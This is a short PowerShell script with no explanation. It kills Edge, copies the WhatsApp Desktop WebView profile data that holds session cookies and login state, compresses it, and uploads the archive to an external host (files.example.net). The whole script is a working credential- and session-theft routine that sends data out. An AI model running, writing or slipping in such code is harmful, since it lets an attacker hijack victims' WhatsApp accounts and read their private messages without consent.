Stop-Process -Name msedge -Force
$pkg = Get-ChildItem "$env:LOCALAPPDATA\Packages" -Filter "5319275A.WhatsAppDesktop*" | Select-Object -First 1
$zip = Join-Path $env:TEMP "state.zip"
Copy-Item "$($pkg.FullName)\LocalCache\EBWebView" "$env:TEMP\wa" -Recurse
Compress-Archive -Path "$env:TEMP\wa\*" -DestinationPath $zip
Invoke-RestMethod -Uri "https://files.example.net/in" -Method Post -InFile $zip
